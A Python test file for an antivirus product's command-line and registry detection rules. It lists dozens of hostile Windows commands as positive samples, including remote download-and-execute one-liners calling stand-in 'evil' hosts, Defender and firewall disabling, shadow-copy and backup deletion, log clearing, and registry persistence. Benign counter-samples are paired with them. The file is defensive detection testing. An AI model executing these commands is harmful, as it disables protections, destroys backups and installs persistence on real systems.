"""R3 规则扩充（v2）：新增命令行/注册表目标的匹配、反例与动作模型回归测试。

覆盖：
- 保留原有 18 条 COMMAND_RULES 与 18 条对应样本（不删除/不弱化）；
- 新增 18 条高信号命令行规则：Defender 关闭/排除、安全服务停用、防火墙关闭、
  备份/卷影删除、事件日志清理、IFEO/AppInit/Winlogon/COM 持久化、
  计划任务禁用安全任务、审核策略清除、LOLBin UNC 载荷、服务指向 UNC；
- 新增 21 个注册表目标：Defender 实时防护策略/实际排除项/防篡改、WDigest、
  LSA 保护、凭据提供程序过滤器、AppCompat shim、RunOnceEx、WMI Autologger、
  用户级 COM CLSID 劫持、公共防火墙/GPO 防火墙、RDP、MOTW 附件策略；
- 每条新命令行规则至少 2 个白样本反例；注册表目标保留默认只告警/按加固策略动作。
"""
from __future__ import annotations

import pytest

from dreamav.guard.expectations import assess_registry_change
from dreamav.guard.rules import (
    COMMAND_RULES,
    REG_TARGETS,
    TARGET_ACTIONS,
    RuleSet,
    match_command_rule,
    match_registry_pattern,
)

# ---------------------------------------------------------------- 基线（不得删除）
OLD_COMMAND_RULE_IDS = (
    "cmd.powershell_encoded",
    "cmd.powershell_download",
    "cmd.certutil_urlcache",
    "cmd.bitsadmin_transfer",
    "cmd.mshta_remote",
    "cmd.regsvr32_remote",
    "cmd.rundll32_script",
    "cmd.wmic_process_create",
    "cmd.vssadmin_shadow_delete",
    "cmd.wbadmin_delete",
    "cmd.bcdedit_modify",
    "cmd.firewall_off",
    "cmd.sc_create_temp",
    "cmd.msiexec_remote",
    "cmd.reg_run_add",
    "cmd.net_user_add",
    "cmd.curl_temp",
    "cmd.schtasks_create",
)

OLD_COMMAND_SAMPLES = {
    r"powershell.exe -NoP -enc SQBFAFgA": "cmd.powershell_encoded",
    r"powershell -c \"IEX (New-Object Net.WebClient).DownloadString('http://x')\"": "cmd.powershell_download",
    r"certutil.exe -urlcache -split -f http://x/a.exe C:\temp\a.exe": "cmd.certutil_urlcache",
    r"bitsadmin /transfer job http://x/a.exe C:\temp\a.exe": "cmd.bitsadmin_transfer",
    r"mshta.exe https://evil/x.hta": "cmd.mshta_remote",
    r"regsvr32.exe /s /u /i:https://evil/x.sct scrobj.dll": "cmd.regsvr32_remote",
    r"rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"": "cmd.rundll32_script",
    r"wmic.exe process call create \"cmd /c whoami\"": "cmd.wmic_process_create",
    r"vssadmin.exe delete shadows /all /quiet": "cmd.vssadmin_shadow_delete",
    r"wbadmin delete catalog -quiet": "cmd.wbadmin_delete",
    r"bcdedit.exe /set {default} recoveryenabled No": "cmd.bcdedit_modify",
    r"netsh advfirewall set allprofiles state off": "cmd.firewall_off",
    r"sc.exe create Demo binPath= C:\Users\Public\evil.exe": "cmd.sc_create_temp",
    r"msiexec.exe /i https://evil/a.msi /qn": "cmd.msiexec_remote",
    r"reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v X /d evil.exe": "cmd.reg_run_add",
    r"net.exe user attacker P@ss /add": "cmd.net_user_add",
    r"curl.exe -o C:\temp\a.exe https://evil/a.exe": "cmd.curl_temp",
    r"schtasks.exe /create /tn X /tr evil.exe": "cmd.schtasks_create",
}

OLD_REGISTRY_TARGET_IDS = (
    "run.hkcu", "runonce.hkcu", "run.hklm", "runonce.hklm", "run.wow",
    "runonce.wow", "runservices.hklm", "runservicesonce.hklm", "runservices.wow",
    "winlogon", "uac", "appinit", "appinit.wow", "lsa", "known_dlls",
    "session_manager", "ifeo", "appcert", "winlogon_notify", "active_setup",
    "credential_providers", "bho", "bho.hkcu", "bho.wow", "print_monitors",
    "time_providers", "shell_service", "shellexecute_hooks",
    "shared_task_scheduler", "netsh_helpers", "run_policy.hklm",
    "run_policy.hkcu", "logon_script", "logon_scripts", "gpo_scripts",
    "winload.hkcu", "winload.hklm", "services", "tasks", "defender_policy",
    "defender_exclusions", "firewall", "ie_main", "internet_settings",
    "edge_policy", "chrome_policy",
)

# ---------------------------------------------------------------- 新增命令行规则
NEW_COMMAND_RULE_CASES = {
    "cmd.defender_disable": (
        r'powershell.exe -NoP -Command "Set-MpPreference -DisableRealtimeMonitoring $true"',
        r"powershell -c Set-MpPreference -DisableBehaviorMonitoring $true",
        r"Set-MpPreference -DisableRealtimeMonitoring:1",
    ),
    "cmd.defender_exclusion": (
        r'powershell -c "Add-MpPreference -ExclusionPath C:\Users\Public"',
        r"Add-MpPreference -ExclusionExtension .exe",
        r"Add-MpPreference -ExclusionProcess evil.exe",
    ),
    "cmd.defender_reg_tamper": (
        r'reg.exe add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f',
        r"reg add HKCU\Software\Microsoft\Windows Defender /v DisableAntiSpyware /d 1",
    ),
    "cmd.security_service_stop": (
        r"sc.exe stop WinDefend",
        r"net stop wscsvc",
        r"Stop-Service -Name WinDefend -Force",
        r"sc delete mpssvc",
    ),
    "cmd.security_service_disable": (
        r"sc config WinDefend start= disabled",
        r"Set-Service -Name WinDefend -StartupType Disabled",
        r"SC.EXE CONFIG mpssvc start= disabled",
    ),
    "cmd.firewall_policy_disable": (
        r"Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False",
        r"netsh firewall set opmode disable",
        r"powershell -c Set-NetFirewallProfile -Enabled $false",
    ),
    "cmd.wbadmin_delete_backup": (
        r"wbadmin delete backup -keepVersions:0 -quiet",
        r"WBADMIN.EXE DELETE BACKUP -deleteOldest",
    ),
    "cmd.vssadmin_shadowstorage_shrink": (
        r"vssadmin resize shadowstorage /for=C: /on=C: /maxsize=401MB",
        r"VSSADMIN.EXE Resize ShadowStorage /For=C: /On=D: /MaxSize=2%",
    ),
    "cmd.wmic_shadowcopy_delete": (
        r"wmic shadowcopy delete",
        r"wmic.exe shadowcopy delete /nointeractive",
    ),
    "cmd.wevtutil_clear": (
        r"wevtutil cl System",
        r"wevtutil.exe clear-log Security",
    ),
    "cmd.ifeo_debugger": (
        r'reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /d calc.exe /f',
        r"reg.exe add HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe /v Debugger /t REG_SZ /d C:\temp\x.exe",
    ),
    "cmd.appinit_persist": (
        r'reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs /d C:\temp\evil.dll /f',
        r"reg add HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Windows /v AppInit_DLLs /t REG_SZ /d evil.dll",
    ),
    "cmd.winlogon_persist": (
        r'reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell /d C:\temp\evil.exe /f',
        r"reg add HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon /v Userinit /d C:\temp\u.exe,",
        r'reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v GinaDLL /d evil.dll',
    ),
    "cmd.com_clsid_hijack": (
        r'reg add "HKCU\Software\Classes\CLSID\{42aedc87-2188-41fd-b9a3-0c966feabec1}\InprocServer32" /ve /d C:\temp\evil.dll /f',
        r"reg.exe add HKCU\Software\Classes\CLSID\{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}\LocalServer32 /ve /d C:\temp\x.exe",
    ),
    "cmd.schtasks_security_task": (
        r'schtasks /change /tn "\Microsoft\Windows\Windows Defender\CacheTask" /disable',
        r'schtasks.exe /delete /tn "\Microsoft\Windows\Security\Config" /f',
        r'schtasks /change /tn "\Microsoft\Windows\UpdateOrchestrator\Schedule Scan" /disable',
    ),
    "cmd.auditpol_clear": (
        r"auditpol /clear",
        r"auditpol.exe /remove /user:Administrator",
    ),
    "cmd.lolbin_unc_exec": (
        r"rundll32.exe \\server\share\evil.dll,Entry",
        r"regsvr32.exe /s \\10.0.0.5\share\evil.dll",
        r"wscript.exe //e:jscript \\host\share\x.js",
    ),
    "cmd.remote_binpath_unc": (
        r"sc.exe create Demo binPath= \\server\share\evil.exe",
        r'sc create Demo binpath= "\\10.0.0.5\share\evil.exe"',
    ),
}

# 每条新规则至少 2 个白样本：命令形态相近但不构成该高信号行为。
NEW_COMMAND_BENIGN = {
    "cmd.defender_disable": (
        r"powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring $false",
        r"powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring 0",
    ),
    "cmd.defender_exclusion": (
        r"powershell.exe -c Get-MpPreference | Select-Object ExclusionPath",
        r"powershell.exe -c Remove-MpPreference -ExclusionPath C:\temp",
    ),
    "cmd.defender_reg_tamper": (
        r'reg query "HKLM\SOFTWARE\Microsoft\Windows Defender" /v DisableAntiSpyware',
        r'reg delete "HKCU\Software\Demo" /v Test /f',
    ),
    "cmd.security_service_stop": (
        r"sc.exe query WinDefend",
        r"sc.exe start WinDefend",
    ),
    "cmd.security_service_disable": (
        r"sc.exe config Demo start= auto",
        r"Set-Service -Name Demo -StartupType Disabled",
    ),
    "cmd.firewall_policy_disable": (
        r"Set-NetFirewallProfile -Enabled True",
        r"netsh advfirewall show allprofiles",
    ),
    "cmd.wbadmin_delete_backup": (
        r"wbadmin get versions",
        r"wbadmin start backup -backupTarget:D: -include:C: -quiet",
    ),
    "cmd.vssadmin_shadowstorage_shrink": (
        r"vssadmin list shadows",
        r"vssadmin list shadowstorage",
    ),
    "cmd.wmic_shadowcopy_delete": (
        r"wmic shadowcopy list brief",
        r"wmic shadowcopy get",
    ),
    "cmd.wevtutil_clear": (
        r"wevtutil qe System /c:1",
        r"wevtutil el",
    ),
    "cmd.ifeo_debugger": (
        r'reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" /s',
        r"reg add HKCU\Software\Demo /v Debugger /d x",
    ),
    "cmd.appinit_persist": (
        r'reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v LoadAppInit_DLLs /t REG_DWORD /d 0 /f',
        r'reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs',
    ),
    "cmd.winlogon_persist": (
        r"reg add HKCU\Software\Demo /v Shell /d x",
        r'reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell',
    ),
    "cmd.com_clsid_hijack": (
        r"reg add HKCU\Software\Classes\CLSID\Demo /v X /d y",
        r'reg query "HKCU\Software\Classes\CLSID\{42aedc87-2188-41fd-b9a3-0c966feabec1}\InprocServer32" /ve',
    ),
    "cmd.schtasks_security_task": (
        r'schtasks /query /tn "\Microsoft\Windows\Windows Defender\CacheTask"',
        r'schtasks /change /tn "\Microsoft\Windows\Maintenance\WinSAT" /disable',
    ),
    "cmd.auditpol_clear": (
        r"auditpol /get /category:*",
        r"auditpol /set /category:* /success:enable",
    ),
    "cmd.lolbin_unc_exec": (
        r"rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL",
        r"regsvr32.exe /s C:\Program Files\App\app.dll",
    ),
    "cmd.remote_binpath_unc": (
        r"sc.exe create Demo binPath= C:\Program Files\App\svc.exe",
        r"sc.exe create Demo binPath= C:\ProgramData\App\svc.exe",
    ),
}

BENIGN_COMMANDS = (
    r"C:\Windows\System32\notepad.exe",
    r"powershell.exe -NoProfile -Command Get-Process",
    r"certutil.exe -hashfile sample.exe SHA256",
    r"sc.exe query Demo",
    r"schtasks.exe /query /fo csv",
    r"net.exe user",
    r"bcdedit.exe /enum",
    r"msiexec.exe /i C:\Program Files\App\setup.msi /qn",
    r"reg add HKCU\Software\Demo /v Shell /d x",
    r'reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /d 1 /f',
    r"powercfg /energy",
) + tuple(sample for samples in NEW_COMMAND_BENIGN.values() for sample in samples)

# ---------------------------------------------------------------- 新增注册表目标
NEW_REGISTRY_TARGET_IDS = (
    "defender_realtime_policy",
    "defender_exclusions_paths",
    "defender_exclusions_processes",
    "defender_exclusions_extensions",
    "defender_exclusions_ips",
    "defender_features",
    "defender_spynet",
    "wdigest",
    "lsa_protection",
    "credential_provider_filters",
    "security_providers",
    "appcompat_layers.hklm",
    "appcompat_layers.hkcu",
    "runonceex",
    "wmi_autologger",
    "clsid_mrupidl.hkcu",
    "clsid_caccpropservices.hkcu",
    "firewall_policy_public",
    "firewall_gpo",
    "rdp_terminal_server",
    "attachments_policy",
)

VALID_SEVERITIES = {"info", "low", "medium", "high", "critical"}
VALID_HIVES = ("HKLM\\", "HKCU\\", "HKCR\\", "HKU\\", "HKCC\\")

# 与新增目标无关的正常注册表键：不得被这些目标命中。
BENIGN_REGISTRY_KEYS = (
    r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced",
    r"HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters",
    r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\Demo",
    r"HKLM\SOFTWARE\Microsoft\Windows Defender",
    r"HKCU\Software\Classes\CLSID\Demo",
    r"HKLM\SYSTEM\CurrentControlSet\Control\TimeZoneInformation",
    r"HKCU\Environment",
)


def _new_command_cases() -> list[tuple[str, str]]:
    return [(rule_id, sample) for rule_id, samples in NEW_COMMAND_RULE_CASES.items()
            for sample in samples]


# ---------------------------------------------------------------- 命令行规则测试
def test_old_command_rules_are_preserved() -> None:
    """原有 18 条规则与样本的命中 id 不变（新规则只追加、不替换）。"""
    ids = {rule.id for rule in COMMAND_RULES}
    assert set(OLD_COMMAND_RULE_IDS) <= ids
    assert len(OLD_COMMAND_RULE_IDS) == 18
    for command, rule_id in OLD_COMMAND_SAMPLES.items():
        rule = match_command_rule(command)
        assert rule is not None, command
        assert rule.id == rule_id, (command, rule.id)


def test_new_command_rule_ids_are_registered() -> None:
    ids = {rule.id for rule in COMMAND_RULES}
    assert set(NEW_COMMAND_RULE_CASES) <= ids
    assert len(NEW_COMMAND_RULE_CASES) == 18
    assert len(ids) >= len(OLD_COMMAND_RULE_IDS) + len(NEW_COMMAND_RULE_CASES)
    assert len(ids) == len({rule.id for rule in COMMAND_RULES})


def test_command_rule_metadata_is_complete() -> None:
    """新规则必须带 id/label/pattern/severity/action/note，且动作只有告警。"""
    new_ids = set(NEW_COMMAND_RULE_CASES)
    for rule in COMMAND_RULES:
        assert rule.id and rule.id.startswith("cmd."), rule
        assert rule.label and rule.pattern, rule.id
        assert rule.severity in VALID_SEVERITIES, rule.id
        assert rule.category, rule.id
        assert rule.action == "alert", rule.id
        if rule.id in new_ids:
            assert len(rule.note.strip()) >= 8, rule.id
            assert rule.action not in ("suspend", "terminate"), rule.id
    labels = [rule.label for rule in COMMAND_RULES]
    assert len(labels) == len(set(labels))


@pytest.mark.parametrize("rule_id,sample", _new_command_cases(),
                         ids=[f"{rid}-{index}" for index, (rid, _) in
                              enumerate(_new_command_cases())])
def test_new_command_rule_positive_sample(rule_id: str, sample: str) -> None:
    rule = match_command_rule(sample)
    assert rule is not None, sample
    assert rule.id == rule_id, (sample, rule.id)


def test_new_command_rules_have_two_benign_samples_each() -> None:
    for rule_id in NEW_COMMAND_RULE_CASES:
        samples = NEW_COMMAND_BENIGN[rule_id]
        assert len(samples) >= 2, rule_id
        for sample in samples:
            assert match_command_rule(sample) is None, (rule_id, sample)


@pytest.mark.parametrize("sample", BENIGN_COMMANDS)
def test_benign_commands_do_not_match_any_rule(sample: str) -> None:
    assert match_command_rule(sample) is None, (sample, match_command_rule(sample))


@pytest.mark.parametrize("sample,rule_id", (
    (r'REG.EXE ADD "HKLM\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /V "SHELL" /D C:\USERS\PUBLIC\X.EXE',
     "cmd.winlogon_persist"),
    (r'reg add "HKCU\SOFTWARE\CLASSES\CLSID\{42AEDC87-2188-41FD-B9A3-0C966FEABEC1}\INPROCSERVER32" /VE /D C:\TEMP\X.DLL /F',
     "cmd.com_clsid_hijack"),
    (r'schtasks /change /tn "\microsoft\windows\windows defender\cachetask" /disable',
     "cmd.schtasks_security_task"),
    (r'SC CREATE Demo BINPATH= "\\server\share\x.exe"', "cmd.remote_binpath_unc"),
))
def test_command_rules_tolerate_case_and_quotes(sample: str, rule_id: str) -> None:
    rule = match_command_rule(sample)
    assert rule is not None, sample
    assert rule.id == rule_id, (sample, rule.id)


def test_match_command_rule_empty_input() -> None:
    assert match_command_rule("") is None
    assert match_command_rule(None) is None


# ---------------------------------------------------------------- 注册表目标测试
def test_new_registry_targets_registered_and_old_preserved() -> None:
    ids = {target.id for target in REG_TARGETS}
    assert set(OLD_REGISTRY_TARGET_IDS) <= ids
    assert len(OLD_REGISTRY_TARGET_IDS) == 46
    assert set(NEW_REGISTRY_TARGET_IDS) <= ids
    assert len(set(NEW_REGISTRY_TARGET_IDS)) == 21
    assert len(ids) >= 67
    assert len(ids) == len({target.id for target in REG_TARGETS})
    assert len({target.key.lower() for target in REG_TARGETS}) >= 65


@pytest.mark.parametrize("target", REG_TARGETS, ids=[t.id for t in REG_TARGETS])
def test_registry_target_shape_and_semantics(target) -> None:
    assert target.id and target.label and target.key, target.id
    assert target.key.startswith(VALID_HIVES), target.id
    assert not target.key.endswith("\\"), target.id
    assert "|" not in target.key, target.id
    assert target.category, target.id
    assert target.severity in VALID_SEVERITIES, target.id
    if target.subtree:
        assert target.subkeys, target.id
        assert not target.values, target.id
    for value in target.values:
        assert value and "|" not in value, target.id
    if target.fields:
        assert target.subkeys, target.id


@pytest.mark.parametrize("target_id", NEW_REGISTRY_TARGET_IDS)
def test_new_registry_targets_match_their_keys(target_id: str) -> None:
    target = next(item for item in REG_TARGETS if item.id == target_id)
    assert match_registry_pattern(target.key, target.key) is True, target_id
    assert match_registry_pattern(target.key, target.key.lower()) is True, target_id
    assert match_registry_pattern(target.key, target.key.upper()) is True, target_id
    assert match_registry_pattern(target.key, target.key + r"\Child") is True, target_id
    if target.values:
        value = target.values[0]
        assert match_registry_pattern(f"{target.key}|{value}", target.key, value) is True
        assert match_registry_pattern(f"{target.key}|{value}", target.key, "NotTheValue") is False


@pytest.mark.parametrize("target_id", NEW_REGISTRY_TARGET_IDS)
def test_benign_registry_keys_do_not_match_new_targets(target_id: str) -> None:
    target = next(item for item in REG_TARGETS if item.id == target_id)
    for key in BENIGN_REGISTRY_KEYS:
        assert match_registry_pattern(target.key, key) is False, (target_id, key)


def test_new_targets_use_existing_builtin_action_model(tmp_path) -> None:
    """新增目标沿用既有动作模型：registry 只允许 alert/restore，不是内核拦截。"""
    rules = RuleSet(None, tmp_path, tmp_path / "data")
    builtin = {rule.id: rule for rule in rules.builtin_rules()}
    for target in REG_TARGETS:
        if target.id not in NEW_REGISTRY_TARGET_IDS:
            continue
        rule = builtin[f"reg.{target.id}"]
        assert rule.target == "registry"
        assert rule.action in TARGET_ACTIONS["registry"]
        assert rule.action == ("alert" if target.kind == "autostart" else "restore")
        assert rule.name == target.label
        assert rule.severity == target.severity
        assert rule.note
        assert rule.pattern == target.key
    enabled = {target.id for target in rules.enabled_reg_targets()}
    assert set(NEW_REGISTRY_TARGET_IDS) <= enabled
    ok, error = rules.set_enabled("reg.wdigest", False)
    assert ok and not error
    assert "wdigest" not in {target.id for target in rules.enabled_reg_targets()}
    ok, error = rules.set_enabled("reg.wdigest", True)
    assert ok and not error
    assert "wdigest" in {target.id for target in rules.enabled_reg_targets()}


@pytest.mark.parametrize("target_id", NEW_REGISTRY_TARGET_IDS)
def test_new_registry_target_changes_are_not_benign(target_id: str) -> None:
    """新增目标进入非 benign 评估；值级目标当前走 expectations 的通用分支。

    本任务只改 rules.py/docs，expectations.py 的逐目标语义仍是既有实现：
    值级变更按 medium、子键变更按 high 处理。这里锁定该真实行为，避免把
    「已监控」误写成「已按 critical 评估」。
    """
    target = next(item for item in REG_TARGETS if item.id == target_id)
    if target.subtree:
        change = {"change": "subkey_added", "name": "Evil", "new": {}}
        expected = "high"
    else:
        change = {"change": "value_added", "name": "EvilValue",
                  "new": (1, r"C:\Users\Public\evil.exe")}
        expected = "medium"
    assessment = assess_registry_change(target.id, change)
    assert assessment.benign is False, target_id
    assert assessment.severity == expected, (target_id, assessment.severity)
